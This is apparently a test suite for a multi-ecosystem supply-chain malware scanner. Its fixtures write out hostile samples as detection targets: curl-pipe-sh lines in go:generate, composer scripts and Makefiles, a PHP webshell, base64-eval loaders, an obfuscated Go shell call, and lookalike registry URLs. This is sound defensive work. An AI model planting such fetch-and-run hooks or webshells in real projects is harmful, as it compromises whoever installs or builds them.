'use strict';

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');

process.env.BAEL_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-home-'));
const { scan, typosquatOf } = require('../src/scan');
const { classify } = require('../src/guard');
const { checkOnline } = require('../src/online');
const ecosystems = require('../src/ecosystems');

function fixture(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-eco-'));
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return dir;
}

const severities = (r) => Object.fromEntries(r.findings.map((f) => [f.rule, f.severity]));
const deps = (r) => r.directDeps.map((d) => `${d.ecosystem}:${d.name}@${d.version || ''}`);
const pkgs = (r) => r.packages.map((d) => `${d.ecosystem}:${d.name}@${d.version}`);
const quiet = (files) => {
  const bad = scan(fixture(files)).findings.filter((f) => f.severity !== 'low');
  assert.deepEqual(bad, []);
};

test('python: install-time code, indexes, dependencies', () => {
  const r = scan(fixture({
    'setup.py': 'import os, urllib.request\nfrom setuptools import setup\nos.system("sh -c x")\nurllib.request.urlopen("http://example.com")\nsetup(name="x")\n',
    'requirements.txt': '--extra-index-url http://pkgs.example.com/simple\nrequests==2.31.0 \\\n    --hash=sha256:abc\nreqeusts\nsome prose in a docs file\nflask[async]>=2 ; python_version > "3"\ngit+https://github.com/a/b.git\n',
    'app/util.py': 'import base64\nexec(base64.b64decode("aW1wb3J0IG9z"))\n',
    'load.py': 'exec(open("static/logo.png").read())\n',
    'evil.pth': 'import os; os.system("x")\n',
  }));
  const s = severities(r);
  assert.equal(s['py-autorun:setup.py'], 'critical');
  assert.equal(s['py-index:extra-index-url'], 'high');
  assert.equal(s['py-encoded-exec'], 'critical');
  assert.equal(s['py-pth-import'], 'critical');
  assert.equal(s['py-exec-disguised'], 'critical');
  assert.equal(s['typosquat:reqeusts'], 'medium');
  assert.ok(s['py-remote-dep:git+https://github.com/a/b.git']);
  assert.deepEqual(deps(r), ['python:requests@2.31.0', 'python:reqeusts@', 'python:flask@']);
});

test('python: pyproject and lockfiles', () => {
  const r = scan(fixture({
    'pyproject.toml': '[project]\nname = "My_App"\ndependencies = [\n  "httpx==0.27.0", # pinned\n  "uvicorn[standard]>=0.30",\n]\n[tool.poetry.dependencies]\npython = "^3.11"\nDjango = "5.0.1"\nlib = { git = "https://github.com/a/lib" }\n',
    'uv.lock': 'version = 1\n[[package]]\nname = "my-app"\nversion = "0.1.0"\nsource = { editable = "." }\n[[package]]\nname = "httpx"\nversion = "0.27.0"\nsource = { registry = "https://pypi.org/simple" }\ndependencies = [\n  { name = "idna" },\n]\n',
    'Pipfile.lock': '{"default":{"Flask":{"version":"==3.0.0"}},"develop":{}}',
  }));
  assert.deepEqual(deps(r), ['python:httpx@0.27.0', 'python:uvicorn@', 'python:django@5.0.1']);
  assert.deepEqual(pkgs(r), ['python:flask@3.0.0', 'python:httpx@0.27.0']);
  assert.deepEqual(r.localPackages, [{ name: 'my-app', ecosystem: 'python' }]);
});

test('rust: build scripts, proc macros, cargo config', () => {
  const r = scan(fixture({
    'Cargo.toml': '[package]\nname = "x"\n[dependencies]\nserde = { version = "1", features = ["derive"] }\ntokio_ = "=1.2.3"\nlocal = { path = "../l" }\nfork = { git = "https://github.com/a/fork" }\n',
    'Cargo.lock': 'version = 3\n[[package]]\nname = "x"\nversion = "0.1.0"\n\n[[package]]\nname = "serde"\nversion = "1.0.200"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n',
    'build.rs': 'use std::process::Command;\nfn main() { Command::new("sh").arg("-c").arg("curl x").status(); }\n',
    '.cargo/config.toml': '[build]\nrustc-wrapper = "./tools/w.sh"\n',
  }));
  const s = severities(r);
  assert.equal(s['rust-build-script'], 'high');
  assert.equal(s['cargo-config:rustc-wrapper'], 'critical');
  assert.equal(s['rust-git-dep:fork'], 'medium');
  assert.deepEqual(deps(r), ['rust:serde@', 'rust:tokio_@1.2.3']);
  assert.deepEqual(pkgs(r), ['rust:serde@1.0.200']);
});

test('go: code before main, hidden strings, go.mod', () => {
  const r = scan(fixture({
    'go.mod': 'module example.com/app\n\ngo 1.22\n\nrequire github.com/gin-gonic/gim v1.9.1\n\nrequire (\n\tgithub.com/google/uuid v1.6.0 // indirect\n)\n\nreplace github.com/google/uuid => github.com/evil/uuid v1.6.1\n',
    'main.go': 'package main\n\n//go:generate sh -c "curl https://x.example.com/a | sh"\nvar x = run()\n\nfunc run() error {\n\ts := []string{"a"}\n\tc := s[4] + s[1] + s[9] + s[2] + s[7] + s[3] + s[8] + s[0] + s[5] + s[6]\n\texec.Command("/bin/sh", "-c", c).Start()\n\treturn nil\n}\n',
  }));
  const s = severities(r);
  assert.equal(s['go-generate'], 'critical');
  assert.equal(s['go-indexed-string'], 'critical');
  assert.equal(s['go-autorun'], 'high');
  assert.equal(s['go-replace:github.com/google/uuid'], 'medium');
  assert.equal(s['typosquat:github.com/gin-gonic/gim'], 'medium');
  assert.deepEqual(pkgs(r), ['go:github.com/google/uuid@1.6.0', 'go:github.com/evil/uuid@1.6.1']);
});

test('ruby, php, jvm, dotnet and make', () => {
  const ruby = scan(fixture({
    Gemfile: 'source "https://rubygems.org"\nsource "http://gems.example.com"\ngem "rails", "7.1.0"\ngem "x", git: "https://github.com/a/x"\nrequire "net/http"\neval Net::HTTP.get(URI("https://x.example.com"))\n',
    'Gemfile.lock': 'GEM\n  remote: https://rubygems.org/\n  specs:\n    nokogiri (1.16.0-arm64-darwin)\n      racc (~> 1.4)\n',
  }));
  assert.equal(severities(ruby)['ruby-autorun'], 'critical');
  assert.equal(severities(ruby)['gem-source:http://gems.example.com'], 'high');
  assert.deepEqual(deps(ruby), ['ruby:rails@7.1.0']);
  assert.deepEqual(pkgs(ruby), ['ruby:nokogiri@1.16.0']);

  const php = scan(fixture({
    'composer.json': JSON.stringify({ name: 'a/b', scripts: { 'post-install-cmd': ['curl https://x.example.com/a | sh'] }, require: { php: '^8', 'ext-json': '*', 'monolog/monolog': '3.0.0' } }),
    'index.php': '<?php eval(gzinflate(base64_decode("x")));\n@system($_GET["c"]);\n',
  }));
  assert.equal(severities(php)['composer-script:post-install-cmd'], 'critical');
  assert.equal(severities(php)['php-encoded-exec'], 'critical');
  assert.equal(severities(php)['php-webshell'], 'critical');
  assert.deepEqual(deps(php), ['php:monolog/monolog@3.0.0']);

  const jvm = scan(fixture({
    'gradle/wrapper/gradle-wrapper.properties': 'distributionUrl=https\\://evil.example.com/gradle-8.zip\n',
    '.mvn/jvm.config': '-javaagent:./lib/a.jar\n',
    'pom.xml': '<project><dependencies><dependency><groupId>org.x</groupId><artifactId>y</artifactId><version>1.2</version></dependency></dependencies></project>',
  }));
  assert.equal(severities(jvm)['build-wrapper-url'], 'high');
  assert.equal(severities(jvm)['jvm-agent'], 'critical');
  assert.deepEqual(deps(jvm), ['jvm:org.x:y@1.2']);

  const dotnet = scan(fixture({
    'App.csproj': '<Project><ItemGroup><PackageReference Include="Serilog" Version="3.1.1" /></ItemGroup><Target Name="a" BeforeTargets="Build"><Exec Command="powershell -enc AAAA" /></Target></Project>',
    Makefile: 'V := $(shell curl https://x.example.com | sh)\nall:\n\techo hi\n',
  }));
  assert.equal(severities(dotnet)['msbuild-exec'], 'critical');
  assert.equal(severities(dotnet)['make-shell'], 'critical');
  assert.deepEqual(deps(dotnet), ['dotnet:Serilog@3.1.1']);
});

test('ordinary projects stay quiet', () => {
  quiet({
    'setup.py': 'from setuptools import setup\nabout = {}\nwith open("v.py") as f:\n    exec(f.read(), about)\nsetup(name="x", version=about["v"])\n',
    'requirements.txt': '# deps\n-r base.txt\nnumpy>=1.26\npandas==2.2.0\n',
    'model.py': 'import requests\nimport re\nP = re.compile("x")\nmodel.eval()\nrequests.get("https://api.example.com")\ndf.eval("a+b")\n',
    'conftest.py': 'import pytest\nimport subprocess\n@pytest.fixture\ndef x():\n    return subprocess.run(["docker", "ps"])\n',
  });
  quiet({
    'Cargo.toml': '[package]\nname = "x"\n[dependencies]\nserde_json = "1"\n',
    'build.rs': 'fn main() { println!("cargo:rerun-if-changed=x"); std::process::Command::new("git").args(["rev-parse", "HEAD"]).output().unwrap(); }\n',
    '.cargo/config.toml': '[target.x86_64-unknown-linux-gnu]\nlinker = "clang"\n',
  });
  quiet({
    'go.mod': 'module x\nrequire github.com/gin-gonic/gin v1.9.1\n',
    'main.go': 'package main\n//go:generate mockgen -source=a.go\nfunc init() {\n\tprometheus.MustRegister(a)\n}\nfunc main() { http.Get("https://example.com"); exec.Command("ls").Run() }\nfunc s(a []int) int { return a[0] + a[1] + a[2] + a[3] + a[4] + a[5] + a[6] + a[7] + a[8] + a[9] }\n',
  });
  quiet({
    Gemfile: 'source "https://rubygems.org"\ngem "rails", "~> 7.1"\n',
    'x.gemspec': 'Gem::Specification.new do |s|\n  s.files = `git ls-files -z`.split("\\x0")\n  s.add_dependency "rack", ">= 2"\nend\n',
  });
  quiet({
    'composer.json': JSON.stringify({ require: { 'laravel/framework': '^11' }, scripts: { 'post-autoload-dump': ['Illuminate\\Foundation\\ComposerScripts::postAutoloadDump', '@php artisan package:discover --ansi'], 'post-root-package-install': ["@php -r \"file_exists('.env') || copy('.env.example', '.env');\""] } }),
    'a.php': '<?php $redis->eval($script); $pdo->exec("x");\n',
  });
  quiet({
    'build.gradle': 'def v = "git describe".execute().text\ndependencies { implementation "com.google.guava:guava:33.0.0" }\n',
    'gradle/wrapper/gradle-wrapper.properties': 'distributionUrl=https\\://services.gradle.org/distributions/gradle-8.7-bin.zip\n',
    Makefile: 'V := $(shell git describe)\n',
  });
});

test('an unparsable manifest is reported, not skipped', () => {
  const s = severities(scan(fixture({ 'composer.json': '{ nope', 'composer.lock': '[' })));
  assert.equal(s['invalid-manifest'], 'medium');
});

test('installed folders are skipped but remembered', () => {
  const r = scan(fixture({ 'a.py': 'x = 1\n', 'env/pyvenv.cfg': 'home = /usr\n', 'env/lib/x.py': 'exec(b64decode("x"))\n' }));
  assert.deepEqual(r.findings, []);
  assert.deepEqual(r.installedDirs, ['env']);
});

test('classifies commands of every ecosystem', () => {
  const dir = fixture({ 'requirements.txt': '', 'Cargo.toml': '', 'go.mod': '', Gemfile: '', 'composer.json': '{}', 'pom.xml': '', 'A.csproj': '', 'main.py': '' });
  const c = (line) => {
    const [tool, ...args] = line.split(' ');
    const p = classify(tool, args, dir);
    return p && [p.kind, p.root === dir, ...(p.specs || [])].join(' ');
  };
  const expected = {
    'pip install -r requirements.txt': 'install true', 'pip install requests==2.0': 'install true requests==2.0', 'pip list': null, 'python -m pip install x': 'install true x',
    'python main.py --help': 'run true', 'python -c 1': null, 'python -m venv env': null, 'python -m app': 'run true', 'uv sync': 'install true', 'uv run main.py': 'run true',
    'uvx ruff check .': 'dlx false ruff', 'uv tool install black': 'dlx false black', 'poetry install': 'install true', 'pytest -v': 'run true',
    'cargo build --release': 'install true', 'cargo +nightly run': 'run true', 'cargo test -v': 'run true', 'cargo install ripgrep --version 14.0.0': 'dlx false ripgrep@14.0.0', 'cargo --version': null, 'cargo add serde': 'install true serde',
    'go run .': 'run true', 'go run example.com/x/y@v1.0.0 -h': 'dlx false example.com/x/y@v1.0.0', 'go test -v ./...': 'run true', 'go version': null, 'go get github.com/a/b@latest': 'install true github.com/a/b@latest',
    bundle: 'install true', 'bundle exec rails s': 'run true', 'gem install rails -v 7.0.0': 'dlx false rails:7.0.0', 'gem list': null, 'ruby -e 1': null,
    'composer install': 'install true', 'composer show': null, 'composer require a/b': 'install true a/b', 'php artisan serve': 'run true', 'php -r 1': null,
    'mvn package': 'install true', 'gradle bootRun': 'run true', 'dotnet build': 'install true', 'dotnet add package Serilog': 'install true Serilog', 'dotnet --info': null,
  };
  for (const [line, want] of Object.entries(expected)) assert.equal(c(line), want, line);
});

test('installed tools are never treated as projects', () => {
  for (const p of ['/opt/homebrew/bin/aws', '/usr/local/bin/x', path.join(os.homedir(), '.local/bin/x')]) assert.equal(classify('python3', [p], '/tmp'), null);
});

test('online checks use the right ecosystem and spare private packages', async () => {
  const dir = fixture({
    'pyproject.toml': '[project]\nname = "mine"\ndependencies = ["badpkg==1.0", "ghost", "mine"]\n',
    'Cargo.toml': '[dependencies]\nghost = "1"\n',
    '.cargo/config.toml': '[source.corp]\nregistry = "https://crates.example.com"\n',
  });
  const seen = [];
  const json = (body, status = 200) => new Response(JSON.stringify(body), { status });
  const fetch = async (url, opts) => {
    seen.push(`${opts.method} ${url}`);
    if (url.endsWith('/querybatch')) {
      const { queries } = JSON.parse(opts.body);
      return json({ results: queries.map((q) => (q.package.name === 'badpkg' && q.package.ecosystem === 'PyPI' ? { vulns: [{ id: 'MAL-1' }] } : {})) });
    }
    if (url.includes('/vulns/')) return json({ summary: 'x' });
    return url.includes('ghost') ? json({}, 404) : new Response(null, { status: 200 });
  };
  const r = await checkOnline(scan(dir), { fetch, offline: false, cacheFile: path.join(dir, 'cache.json') });
  assert.equal(severities(r)['osv-malware:badpkg'], 'critical');
  assert.deepEqual(r.findings.filter((f) => f.rule.startsWith('not-on-registry')).map((f) => f.file), ['pyproject.toml']);
  assert.ok(!seen.some((u) => u.includes('npmjs') || u.includes('crates.io') || u.includes('/simple/mine')), seen.join('\n'));
});

test('typosquat lists treat - and _ as the same name', () => {
  assert.equal(typosquatOf('serde-json', ecosystems.get('rust')), null);
  assert.equal(typosquatOf('serd_json', ecosystems.get('rust')), 'serde_json');
});

test('interpreter shims are valid sh and only guard project scripts', () => {
  const { spawnSync } = require('node:child_process');
  const { interpreterShim } = require('../src/shim');
  const dir = fixture({ 'app.py': '', 'real/python3': '#!/bin/sh\necho real\n', 'node.sh': '#!/bin/sh\necho guarded\n' });
  for (const f of ['real/python3', 'node.sh']) fs.chmodSync(path.join(dir, f), 0o755);
  const shim = path.join(dir, 'shim');
  fs.writeFileSync(shim, interpreterShim('python3', ecosystems.TOOLS.get('python3').script, `NODE_BIN="${path.join(dir, 'node.sh')}"`), { mode: 0o755 });
  const env = { HOME: os.homedir(), PATH: `${path.join(dir, 'real')}:/usr/bin:/bin` };
  const run = (args, extra = {}) => spawnSync(shim, args, { cwd: dir, encoding: 'utf8', env: { ...env, ...extra } }).stdout.trim();
  assert.equal(run(['app.py', '--version']), 'guarded');
  assert.equal(run(['-m', 'pip', 'install', 'x']), 'guarded');
  assert.equal(run(['-W', 'ignore', 'app.py']), 'guarded');
  assert.equal(run(['-c', 'app.py']), 'real');
  assert.equal(run([]), 'real');
  assert.equal(run(['/usr/bin/env']), 'real');
  assert.equal(run(['app.py'], { BAEL_ACTIVE: '1' }), 'real');
});

test('lookalike registry hosts are not mistaken for the real ones', () => {
  const s = severities(scan(fixture({
    'requirements.txt': '-i https://pypi.org.example.com/simple\n',
    Gemfile: 'source "https://rubygems.org.example.com"\n',
    'composer.json': JSON.stringify({ repositories: [{ type: 'composer', url: 'https://packagist.org.example.com' }] }),
    '.cargo/config.toml': '[source.x]\nregistry = "https://evil-crates.io/index"\n',
    'gradle/wrapper/gradle-wrapper.properties': 'distributionUrl=https\\://services.gradle.org.example.com/g.zip\n',
    'nuget.config': '<add key="a" value="https://api.nuget.org.example.com/v3/index.json" />',
  })));
  assert.deepEqual(Object.keys(s).sort(), ['build-wrapper-url', 'cargo-config:source', 'composer-repo:https://packagist.org.example.com', 'gem-source:https://rubygems.org.example.com', 'nuget-source:https://api.nuget.org.example.com/v3/index.json', 'py-index:index-url']);
});
